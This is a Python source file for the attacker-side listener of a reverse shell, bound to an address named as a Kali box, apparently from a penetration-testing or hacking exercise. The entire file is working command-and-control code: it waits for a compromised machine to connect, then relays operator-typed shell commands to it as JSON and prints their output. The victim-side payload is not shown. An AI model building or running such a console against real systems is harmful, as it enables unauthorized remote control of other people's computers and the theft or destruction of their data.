import json
import socket

import config

LISTENER_IP = config.KALI_BOX_IP
LISTENER_PORT = config.LISTENER_PORT
RECV_BUFFER_SIZE = 1024


def server(ip, port):
    global target
    with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as listener:
        listener.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        listener.bind((ip, port))
        listener.listen(0)
        print('Listening...')
        target, address = listener.accept()
        print(f'Got connection from {address}')


def send(data):
    json_data = json.dumps(data)
    target.send(json_data.encode('utf-8'))


def receive():
    json_data = ''
    while True:
        try:
            json_data += target.recv(RECV_BUFFER_SIZE).decode('utf-8')
            return json.loads(json_data)
        except ValueError:
            continue


def run():
    while True:
        command = input('Shell#: ')
        send(command)
        result = receive().encode('utf-8')
        print(result.decode('utf-8'))


if __name__ == '__main__':
    server(LISTENER_IP, LISTENER_PORT)
    run()
